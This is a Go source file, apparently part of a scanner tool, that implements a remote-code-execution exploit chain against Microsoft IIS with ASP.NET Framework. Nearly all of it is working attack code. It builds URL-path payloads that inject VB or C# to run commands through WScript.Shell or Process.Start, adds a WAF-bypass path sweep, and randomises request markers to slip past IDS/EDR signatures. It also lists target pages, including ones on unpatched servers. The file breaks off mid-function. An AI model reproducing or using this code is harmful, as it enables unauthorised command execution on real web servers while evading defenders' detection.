package shortscan

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"fmt"
	"net"
	nurl "net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"
	"github.com/fatih/color"
)

// NemesIIS — CVE-2026-142748, unauthenticated RCE in Microsoft IIS + ASP.NET
// Framework. Ported into shortscan from the public Python PoC (Searchlight Cyber /
// VulnCheck disclosure, 2026-12-08 Patch Tuesday). Self-contained module: a check
// mode that validates the flaw by making the target echo a random marker, and an
// exec mode that runs one command per --cmd.
//
// Vulnerability chain (three gadgets):
//   A  Legacy .NET path handling treats "..." as ".." while IsSuspiciousPhysicalPath
//      degrades to a weak "\.." check once the path exceeds 259 chars (or has a colon).
//   B  A dangling savedQuery pointer in aspnet_filter.dll's cookieless handling
//      "/(X(A))/" smuggles "\..\.." into PathInfo while Request.Path normalises to
//      "/", bypassing the colon and length checks.
//   C  VBCodeGenerator.GenerateLinePragmaStart() writes the physical path verbatim
//      into #ExternalSource("..."); the Unicode quote U+201D closes the string early
//      and injects VB whose "Shared Sub New" runs before the "leading .." exception.
//
// The landing page is the DCS-compressed aspnet_webadmin default.aspx in WinSxS,
// which ASP.NET compiles as VB. The whole exploit lives in a single byte-exact URL
// path (backslashes, a bare "?", percent-encoded Unicode), so this module talks over
// a raw socket like the desync probe — net/http would normalise the path and break it.
//
// Target requirements (all must hold): IIS + ASP.NET Framework 4.x; targetFramework
// < 4.6.2; the 2026-12-08 patch not applied; webroot on C: (for the universal
// technique); requests reach page compilation (no auth / IP allowlist blocking).
//
// AUTHORISED USE ONLY. check and exec both achieve code execution on the target
// (check writes a benign marker; exec runs the given command) — run them only against
// systems you are explicitly authorised to test.

// Unicode characters that are valid in a Windows file name but let us break out of
// the VB #ExternalSource string literal and inject code.
const (
	nemesLS = "\u2028" // LINE SEPARATOR: VB line separator
	nemesLQ = "\u201c" // LEFT DOUBLE QUOTATION MARK: VB string delimiter
	nemesRQ = "\u201d" // RIGHT DOUBLE QUOTATION MARK
)

const (
	// http.sys UrlSegmentMaxLength: the injection is a single URL path segment and a
	// longer one is rejected with 400 before IIS/ASP.NET see it.
	nemesMaxSegmentDefault = 260
	// The physical path must exceed this to trigger the weak IsSuspiciousPhysicalPath
	// branch, so the "page" technique pads the fake directory past it.
	nemesPhysPathLimit = 259
	nemesDotsDefault   = 8 // "..." segments; must be >= depth from webroot back to C:\
)

var nemesWinsxsPrefix = "Windows/WinSxS/"

// nemesSafe are the URL-path characters sent verbatim; everything else in the
// injection fragment is percent-encoded. '/', '?', '\\', '#', '"' and space are
// deliberately excluded — they would break path segmentation or the VB source.
const nemesSafe = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-._~!$'()*+,;=:@&"

// nemesMarks are the per-run RANDOMISED identifiers injected into the payload and
// the request. The public PoCs hardcode "NEMESIIS-RCE", "NEMESIIS-END",
// "X-NemesIIS", "X-C", "X-Cmd", the %TEMP%\o/%TEMP%\e file names and the
// "ssss…"/"?x" URL padding, which are by now in WAF/IDS/EDR signature sets. Every
// one of these strings is purely self-referential within a single run, so
// randomising them per invocation keeps detection working while making the on-wire
// bytes miss those static signatures. (The structural URL mechanics — the
// /(X(A))/ cookieless token, the "..." traversal and the "\.." PathInfo tail — are
// load-bearing for the bug and cannot be randomised.)
type nemesMarks struct {
	markA, markB string         // body marker, written as two separate string literals
	markFull     string         // markA+markB: reassembled server-side; detection target
	markRe       *regexp.Regexp // markFull + machine-name capture
	hdrName      string         // response-header channel name
	hdrVal       string         // response-header channel value (per-run nonce)
	cmdHdr       string         // request header carrying the command (temp mode)
	shellHdr     string         // request header carrying the command (shell mode)
	outFile      string         // %TEMP% stdout file name (temp mode)
	errFile      string         // %TEMP% stderr file name (temp mode)
	endMark      string         // end-of-output marker (temp mode)
	pad          string         // PathInfo padding segment (shape only)
	query        string         // trailing query suffix ("?" + filler)
}

// nemesNewMarks generates a fresh randomised marker set for one run. The cmd/shell
// request headers are kept SHORT (X- + 3 random alnum = 5 chars total, same length
// as the legacy "X-Cmd" / "X-C" the public PoCs hardcode) because the whole psi
// payload is inlined into a single URL segment capped at http.sys's 260-char
// UrlSegmentMaxLength. 3 random chars = 46656 combinations, which is enough to
// miss static signatures without burning the budget.
func nemesNewMarks() *nemesMarks {
	markA, markB := randAlnum(6), randAlnum(5)
	m := &nemesMarks{
		markA:    markA,
		markB:    markB,
		markFull: markA + markB,
		// Tight budget for the check payload — "X-" + 3 random = 5 chars matches
		// the legacy "X-Cmd" shape; 6-char random value still gives ~2 billion
		// combinations, enough to miss static signatures on the v1.91 shape.
		hdrName:  "X-" + randAlnum(3),
		hdrVal:   randAlnum(6),
		// 3 random alnum suffix = 5 chars total (same length as legacy "X-Cmd" / "X-C").
		// Short on purpose: the payload inlines these header names into the VB
		// source, which is already tight against the 260-byte budget.
		cmdHdr:   "X-" + randAlnum(3),
		shellHdr: "X-" + randAlnum(3),
		// Short %TEMP% file names keep the read payload inside the 260-byte budget.
		// They're still randomised per run so two runs don't collide on disk.
		outFile:  randAlnum(3),
		errFile:  randAlnum(3),
		endMark:  randAlnum(12),
		pad:      randAlnum(42),
		query:    "?" + randAlnum(3),
	}
	m.markRe = regexp.MustCompile(regexp.QuoteMeta(m.markFull) + `([^\s<>&"']{1,63})`)
	return m
}

// nemesWinsxsFull is the full, priority-ordered WinSxS aspnet_webadmin directory
// candidate list (the trailing hash is a content hash that cannot be derived
// offline, so enumeration is the only option). Standalone --nemesiis and --full try
// all of these; the quiet --auto hook tries only the confirmed head (nemesWinsxsAuto).
var nemesWinsxsFull = []string{
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
	"arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
}

// nemesWinsxsAuto is the confirmed head of the candidate list used by the quiet
// --auto hook so a non-vulnerable host costs a handful of requests, not ~60. The
// exhaustive list runs under standalone --nemesiis and --full.
var nemesWinsxsAuto = nemesWinsxsFull[:7]

// nemesCSharpPages are the DefaultWsdlHelpGenerator.aspx copies shipped with every
// .NET Framework install. They compile as C# (not VB), so the csharp technique
// targets them with a C#-syntax payload instead of the VB one every WinSxS page
// uses. Six paths = 3 CLR versions × 2 architectures; the arch the IIS worker
// runs under pins which one serves. Matches PoC-NemesIIS's csharp_auto_pages.
var nemesCSharpPages = []string{
	"Windows/Microsoft.NET/Framework64/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
	"Windows/Microsoft.NET/Framework/v4.0.30319/Config/DefaultWsdlHelpGenerator.aspx",
	"Windows/Microsoft.NET/Framework64/v2.0.50727/Config/DefaultWsdlHelpGenerator.aspx",
	"Windows/Microsoft.NET/Framework/v2.0.50727/Config/DefaultWsdlHelpGenerator.aspx",
	"Windows/Microsoft.NET/Framework64/v1.1.4322/Config/DefaultWsdlHelpGenerator.aspx",
	"Windows/Microsoft.NET/Framework/v1.1.4322/Config/DefaultWsdlHelpGenerator.aspx",
}

// nemesExtraPages are other WinSxS pages compiled as VB.NET (stored compressed, no
// language directive): PowerShell Web Access and RD Web Access on Windows Server
// 2012 R2 / 2016 / 2019 / 2022 — crucially, Server 2012 R2 gets NO patch for this
// CVE, and there the aspnet_webadmin page does not serve (its master page is
// missing), so these ARE the route. Each entry is a full "<dir>/<page>" relative to
// C:\WinSxS, so nemesResolveTargets uses it verbatim. The last six are the measured
// 8.3 short-name aliases of the 2012 R2 pages (work where 8dot3 creation is enabled).
// Appended to the full candidate set (standalone --nemesiis and --full), not the
// --auto head.
var nemesExtraPages = []string{
	"Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4/logon.aspx",
	"Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.17031_en-us_2b224b0f4c5e3256/logon.aspx",
	"Windows/WinSxS/amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e/Logon.aspx",
	"Windows/WinSxS/amd64_ram-site-rdp_31bf3856ad364e35_6.3.9600.16384_none_49efcfc9edd491c0/RDP.aspx",
	"Windows/WinSxS/amd64_ram-site-fs_31bf3856ad364e35_6.3.9600.16384_none_17416cf2670cc70d/files.aspx",
	"Windows/WinSxS/amd64_ram-media-video_31bf3856ad364e35_6.3.9600.16384_none_5e2a1e2128c1b8ba/Browser.aspx",
	"Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c/logon.aspx",
	"Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9/logon.aspx",
	"Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7/logon.aspx",
	// 8.3 short-name aliases measured on IIS 8.5 (Server 2012 R2, 8dot3 enabled).
	"Windows/WinSxS/MSCF01~1.163/logon.aspx",
	"Windows/WinSxS/MSIL_M~3.170/logon.aspx",
	"Windows/WinSxS/AMD488~1.163/Logon.aspx",
	"Windows/WinSxS/AMD417~1.163/RDP.aspx",
	"Windows/WinSxS/AM14D8~1.163/files.aspx",
	"Windows/WinSxS/AM3668~1.163/Browser.aspx",
}

// nemesDefaultCandidates is the exhaustive set for standalone --nemesiis / --full:
// every aspnet_webadmin directory plus the extra PSWA/RD-Web pages.
func nemesDefaultCandidates() []string {
	out := make([]string, 0, len(nemesWinsxsFull)+len(nemesExtraPages))
	out = append(out, nemesWinsxsFull...)
	out = append(out, nemesExtraPages...)
	return out
}

// nemesOptions carries the tunables for one check/exec run.
type nemesOptions struct {
	technique   string // universal | page | page-cookieless
	page        string // existing VB page for the page techniques
	basePath    string // application virtual directory (default "/")
	dots        int    // number of "..." segments (universal)
	maxSegment  int    // http.sys UrlSegmentMaxLength
	winsxs      []string
	candidates  []string // resolved WinSxS dir/page list (nemesDefaultCandidates by default)
	execMode    string   // temp (two-request %TEMP%) | shell (one-request WScript.Shell)
	urlStyle    string   // plain | case | backslash | combo | sweep (WAF bypass variants)
	stopOnFirst bool
}

// nemesURLStyles lists the URL-shape variants used when urlStyle="sweep": each
// candidate is tried against every style until one passes a WAF that regexes on
// the literal "Windows/WinSxS/". HTTP.sys normalises these back to a canonical
// path server-side, so the exploit still lands — the bytes a WAF inspects are
// what change.
var nemesURLStyles = []string{"plain", "case", "backslash", "combo"}

// nemesStylesToTry returns the url-style sequence for one candidate. Default
// "plain" or any explicit style gives a single pass; "sweep" cycles every
// variant so one candidate yields 4 on-wire bytes shapes (useful when a WAF
// regex is the only thing blocking a known-vulnerable target).
func nemesStylesToTry(style string) []string {
	if style == "sweep" {
		return nemesURLStyles
	}
	for _, s := range nemesURLStyles {
		if s == style {
			return []string{style}
		}
	}
	return []string{"plain"}
}

// nemesApplyURLStyle rewrites "Windows/WinSxS/" inside a universal-technique
// landing path to the chosen WAF-bypass shape. Only affects the WinSxS prefix;
// the file name and the hash components are left untouched.
func nemesApplyURLStyle(targetRel, style string) string {
	// Only the leading Windows/WinSxS prefix is reshaped; everything after it
	// (including the 8.3 aliases and extra-page directories) stays intact so a
	// signature on the aspnet_webadmin hash is NOT the thing we're trying to dodge.
	const prefix = "Windows/WinSxS/"
	if !strings.HasPrefix(targetRel, prefix) {
		return targetRel
	}
	tail := strings.TrimPrefix(targetRel, prefix)
	switch style {
	case "case":
		return "WiNdOwS/WiNsXs/" + tail
	case "backslash":
		return "Windows\\WinSxS\\" + tail
	case "combo":
		return "WiNdOwS\\WiNsXs\\" + tail
	default: // plain
		return targetRel
	}
}

// nemesOutput is the JSON record for a NemesIIS check/exec result.
type nemesOutput struct {
	Type       string `json:"type"` // "nemesiis"
	Cve        string `json:"cve"`
	Mode       string `json:"mode"` // check | exec
	Target     string `json:"target"`
	Technique  string `json:"technique"`
	Vulnerable bool   `json:"vulnerable"`
	Machine    string `json:"machine,omitempty"`
	Landing    string `json:"landing,omitempty"`
}

func nemesNeedsColon(technique string) bool {
	// Only the VulnCheck "page" technique must NOT carry a colon (otherwise the
	// Request.Path check rejects it with 400).
	return technique != "page"
}

// nemesPayloadLines returns the VB lines that, joined with U+2028, become the
// injected content. Every payload is BUDGETED so the full segment (with
// per-run randomised marker/header/file identifiers) fits http.sys's 260-byte
// UrlSegmentMaxLength when UTF-8-decoded — the curly quotes (U+201C/201D) and
// line separator (U+2028) cost 3 bytes each after decode, which is why
// payloads that looked under budget as rune counts were still rejected with
// 400 Bad Request. If a target raised UrlSegmentMaxLength, --nemesiis-max-segment
// widens the local check to match.
//
// kind is "check" | "spawn" | "read" | "shell" | "psi" | "stage"; m carries
// the per-run randomised identifiers.
func nemesPayloadLines(kind string, colon bool, m *nemesMarks) []string {
	head := ""
	if colon {
		head = ":"
	}
	head += nemesRQ + ",1)"

	var body []string
	switch kind {
	case "check":
		// Body marker in two halves ("abcdef" + "pqrs1") concatenated with
		// MachineName so a URL-echoing error page can't forge it. Adds the
		// response header channel via AddHeader (shorter than r.Headers("X")=...).
		body = []string{
			"Dim r=HttpContext.Current.Response",
			"r.AddHeader(" + nemesLQ + m.hdrName + nemesRQ + "," + nemesLQ + m.hdrVal + nemesRQ + ")",
			"r.Write(" + nemesLQ + m.markA + nemesRQ + " & " + nemesLQ + m.markB + nemesRQ + " & System.Environment.MachineName):r.End",
		}
	case "spawn":
		// WScript.Shell.Run(cmd, 0, True) — bWaitOnReturn=True so the request
		// blocks until the command finishes and %TEMP% has both files. Replaces
		// v1.91's .NET Diagnostics.Process.Start(New ProcessStartInfo…).WaitForExit()
		// which was ~278 bytes decoded (over the 260-byte budget). The caller
		// prefixes "cmd /c " onto the user command — see nemesBuildCmdline.
		body = []string{
			"Dim h=HttpContext.Current",
			"CreateObject(" + nemesLQ + "WScript.Shell" + nemesRQ + ").Run(h.Request.Headers(" + nemesLQ + m.cmdHdr + nemesRQ + "),0,True)",
		}
	case "read":
		// 3-char randomised file names (m.outFile/errFile keep the budget tight);
		// Dim h / Dim r aliases keep the whole thing under 260 bytes.
		body = []string{
			"Dim h=HttpContext.Current", "Dim r=h.Response",
			"Dim t=System.IO.Path.GetTempPath",
			"r.WriteFile(t & " + nemesLQ + m.outFile + nemesRQ + ")",
			"r.WriteFile(t & " + nemesLQ + m.errFile + nemesRQ + ")",
			"r.End",
		}
	case "shell":
		// WScript.Shell.Exec reads the command from a header and reflects StdOut
		// in the body. Inlined into h.Response.Write(...) as a single expression
		// (no "Dim o=") so the whole payload fits the 260-byte budget.
		body = []string{
			"Dim h=HttpContext.Current",
			"h.Response.Write(CreateObject(" + nemesLQ + "WScript.Shell" + nemesRQ + ").Exec(h.Request.Headers(" + nemesLQ + m.shellHdr + nemesRQ + ")).StdOut.ReadAll()):h.Response.End",
		}
	case "psi":
		// Same as shell but also pipes stderr: stdout and stderr are CONCATENATED
		// in the response body with no separator. v1.91's Chr(1) separator cost
		// 8 extra bytes and blew the budget, so psi now joins the streams directly
		// — the client can't tell them apart (use temp mode when you need that).
		// Still 1 request, no disk, captures both streams' bytes.
		body = []string{
			"Dim h=HttpContext.Current", "Dim r=h.Response",
			"Dim o=CreateObject(" + nemesLQ + "WScript.Shell" + nemesRQ + ").Exec(h.Request.Headers(" + nemesLQ + m.shellHdr + nemesRQ + "))",
			"r.Write(o.StdOut.ReadAll()&o.StdErr.ReadAll()):r.End",
		}
	case "stage":
		// Fire-and-forget: WScript.Shell.Run(cmd, 0, False) — hidden window,
		// bWaitOnReturn=False. The response body is empty by design; a 200 OK
		// status alone is the "dispatched" signal. Dropped v1.91's "OK" echo to
		// shave bytes.
		body = []string{
			"Dim h=HttpContext.Current",
			"CreateObject(" + nemesLQ + "WScript.Shell" + nemesRQ + ").Run(h.Request.Headers(" + nemesLQ + m.shellHdr + nemesRQ + "),0,False)",
		}
	default:
		return nil
	}

	lines := []string{head, "#If P=0", "End Sub", "Shared Sub New"}
	lines = append(lines, body...)
	lines = append(lines, "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf")
	return lines
}

func nemesPayloadText(kind string, colon bool, m *nemesMarks) string {
	return strings.Join(nemesPayloadLines(kind, colon, m), nemesLS)
}

// nemesPct percent-encodes the injection fragment into an ASCII-safe URL path piece.
func nemesPct(text string) string {
	var b strings.Builder
	for _, r := range text {
		if r < 128 && strings.ContainsRune(nemesSafe, r) {
			b.WriteRune(r)
			continue
		}
		for _, by := range []byte(string(r)) {
			fmt.Fprintf(&b, "%%%02X", by)
		}
	}
	return b.String()
}

// nemesCheckSegment rejects characters that would break path segmentation or the VB
// source before the fragment is encoded.
func nemesCheckSegment(text string) error {
	for _, bad := range []string{"/", "?", "\\", "\r", "\n", "\x00"} {
		if strings.Contains(text, bad) {
			return fmt.Errorf("payload contains forbidden character %q", bad)
		}
	}
	if strings.Contains(text, `"`) {
		return fmt.Errorf("payload contains an ASCII double quote")
	}
	return nil
}

// nemesMakeSegment builds the injection URL segment: payload + line separator +
// single-quote comment + nonce (which makes VB swallow everything the generator
// appends and keeps the virtual path unique so Shared Sub New runs once).
func nemesMakeSegment(body, nonce string) (string, error) {
	segment := body + nemesLS + "'" + nonce
	if err := nemesCheckSegment(segment); err != nil {
		return "", err
	}
	return segment, nil
}

func nemesAssertSegment(segment string, limit int) error {
	if limit <= 0 {
		limit = nemesMaxSegmentDefault
	}
	// http.sys's UrlSegmentMaxLength is measured in BYTES of the UTF-8 decoded
	// URL path segment, not code points. The injected curly quotes (U+201C/201D)
	// and line separator (U+2028) are each 3 bytes in UTF-8, so a 240-rune
	// payload with 20 of those chars is 280 bytes on the wire after http.sys
	// decodes it — enough to trigger a 400 Bad Request even though it looked
	// "under budget" when counted as runes. Measure len(segment) (Go strings are
	// UTF-8 so len is byte count) and match what http.sys actually enforces.
	//
	// For the csharp technique the segment arrives pre-percent-encoded (every
	// byte is ASCII), so len() still gives the post-decode length here too — the
	// %2522 and %E2%80%A8 escapes are what http.sys will decode.
	if n := len(segment); n > limit {
		return fmt.Errorf("injection segment is %d bytes > %d (http.sys UrlSegmentMaxLength in UTF-8 bytes); shorten the payload or raise --nemesiis-max-segment if the target raised that registry value", n, limit)
	}
	return nil
}

// nemesCookielessPath wraps the injection segment in a "/(X(A))/" cookieless session
// and appends a PathInfo tail that reduces Request.Path to "/". The padding segment
// and trailing query filler come from the per-run marks (shape preserved, bytes
// randomised).
func nemesCookielessPath(basePath, segment, suffix string, pathInfoDepth int, m *nemesMarks) string {
	return strings.TrimRight(basePath, "/") +
		"/(X(A))/" + nemesPct(segment) +
		suffix +
		"/" + m.pad +
		"/..?" + strings.Repeat("\\..", pathInfoDepth) +
		m.query
}

// nemesBuildUniversal builds the universal (WinSxS) request path. urlStyle (plain|
// case|backslash|combo) reshapes the on-wire Windows/WinSxS/ bytes for WAF bypass
// without changing the exploit's semantics: HTTP.sys canonicalises the path, so
// IIS still routes to the same file.
func nemesBuildUniversal(targetRel, basePath, body, nonce, urlStyle string, dots, maxSegment int, m *nemesMarks) (string, error) {
	segment, err := nemesMakeSegment(body, nonce)
	if err != nil {
		return "", err
	}
	if err := nemesAssertSegment(segment, maxSegment); err != nil {
		return "", err
	}
	// pathInfoDepth is derived from the ORIGINAL component count — it matches the
	// Request.Path after http.sys normalisation, which has already reduced any
	// backslash separator to forward slash. Do not count the reshaped form.
	components := strings.Split(targetRel, "/")
	// "\.." count in PathInfo must equal the pre-normalisation segment count so
	// Request.Path reduces to "/" (bypassing the colon check) while PathInfo's own
	// normalisation throws (after compile/instantiation).
	pathInfoDepth := 1 + dots + len(components) + 1
	suffix := strings.Repeat("/...", dots) + "/" + nemesApplyURLStyle(targetRel, urlStyle)
	return nemesCookielessPath(basePath, segment, suffix, pathInfoDepth, m), nil
}

// nemesBuildPageCookieless builds the cookieless single-"..." path at an existing VB page.
func nemesBuildPageCookieless(page, basePath, body, nonce string, maxSegment int, m *nemesMarks) (string, error) {
	segment, err := nemesMakeSegment(body, nonce)
	if err != nil {
		return "", err
	}
	if err := nemesAssertSegment(segment, maxSegment); err != nil {
		return "", err
	}
	parts := strings.Split(strings.Trim(page, "/"), "/")
	pathInfoDepth := 1 + 1 + len(parts) + 1
	suffix := "/.../" + strings.Join(parts, "/")
	return nemesCookielessPath(basePath, segment, suffix, pathInfoDepth, m), nil
}

// nemesBuildPage builds the VulnCheck-style path (needs an existing VB page, padded
// so the physical path exceeds nemesPhysPathLimit).
func nemesBuildPage(page, basePath, body, nonce string, maxSegment int) (string, error) {
	raw, err := nemesMakeSegment(body, nonce)
	if err != nil {
		return "", err
	}
	const minSegment = 250
	// Pad to minSegment BYTES (matches nemesAssertSegment's byte measure, and the
	// physical path length http.sys enforces).
	segment := strings.Repeat("A", max(0, minSegment-len(raw))) + raw
	if err := nemesAssertSegment(segment, maxSegment); err != nil {
		return "", err
	}
	return strings.TrimRight(basePath, "/") + "/" + nemesPct(segment) + "/..%20/" + strings.TrimLeft(page, "/"), nil
}

// nemesBuildPath dispatches to the configured technique. urlStyle only matters
// for the universal technique (the WinSxS path is what a WAF would regex on);
// the page techniques land on the operator-supplied page and have no WinSxS.
func nemesBuildPath(o nemesOptions, targetRel, body, nonce, urlStyle string, m *nemesMarks) (string, error) {
	switch o.technique {
	case "page":
		return nemesBuildPage(o.page, o.basePath, body, nonce, o.maxSegment)
	case "page-cookieless":
		return nemesBuildPageCookieless(o.page, o.basePath, body, nonce, o.maxSegment, m)
	case "csharp":
		// body is the pre-encoded C# segment (nemesBuildCSharpSegment); concat as-is.
		return nemesBuildCSharpPath(targetRel, o.basePath, body, o.dots, o.maxSegment)
	default:
		return nemesBuildUniversal(targetRel, o.basePath, body, nonce, urlStyle, o.dots, o.maxSegment, m)
	}
}

// nemesBuildCSharpSegment builds the PRE-ENCODED URL segment for the csharp
// technique. Unlike the VB payload (which uses Unicode curly quotes to close the
// #ExternalSource literal), the C# #line pragma opens with an ASCII double quote
// that is ILLEGAL in a Windows file name. The public PoC gets around this by
// sending "%2522": the first HTTP decode yields "%22", and the compiler's #line
// parser double-decodes to a real " that closes the literal — after that U+2028
// is a valid C# line terminator and "#warning" ends the file.
//
// kind is "check" (writes a nonce marker to the response body + ends) or "shell"
// (runs a command from a header and reflects StdOut). The segment is returned
// ALREADY encoded; nemesBuildCSharpPath concatenates it verbatim.
func nemesBuildCSharpSegment(kind, marker, nonce, cmdHdr, inlineCmd string) string {
	const dq = "%2522" // double-encoded ASCII " (survives one decode, then #line decodes the other)
	const ls = "%E2%80%A8"
	switch kind {
	case "check":
		return ":CSRUN" + nonce + dq + ls +
			"Response.Write(" + dq + marker + dq + ")%3B" +
			"Response.End()%3B" + ls +
			"%23warning%20CS_RUN_MARKER"
	case "shell":
		// DefaultWsdlHelpGenerator.aspx imports System.Diagnostics via its page
		// directive, so Process / ProcessStartInfo are in scope without the full
		// "System.Diagnostics." prefix. 218 bytes decoded. Fits the default
		// 260-byte budget, but some edges run below ~200 bytes — that's what
		// inline is for.
		src := "Response.Write(Process.Start(" +
			"new%20ProcessStartInfo(" + dq + "cmd" + dq + "," +
			"Request.Headers%5B" + dq + cmdHdr + dq + "%5D)" +
			"%7BRedirectStandardOutput=true,UseShellExecute=false%7D)" +
			".StandardOutput.ReadToEnd())%3BResponse.End()%3B"
		return ":CSCMD" + nonce + dq + ls + src + ls + "%23warning%20x"
	case "inline":
		// Command inlined into the payload (no Request.Headers reference) so the
		// segment stays ~30 bytes smaller than shell on short commands. Grows with
		// the command length — a budget-starved edge might accept "whoami" (205
		// bytes decoded) but not "powershell -nop -c …". Command is passed
		// already percent-encoded into the "/c <cmd>" argument.
		src := "Response.Write(Process.Start(" +
			"new%20ProcessStartInfo(" + dq + "cmd" + dq + "," +
			dq + inlineCmd + dq + ")" +
			"%7BRedirectStandardOutput=true,UseShellExecute=false%7D)" +
			".StandardOutput.ReadToEnd())%3BResponse.End()%3B"
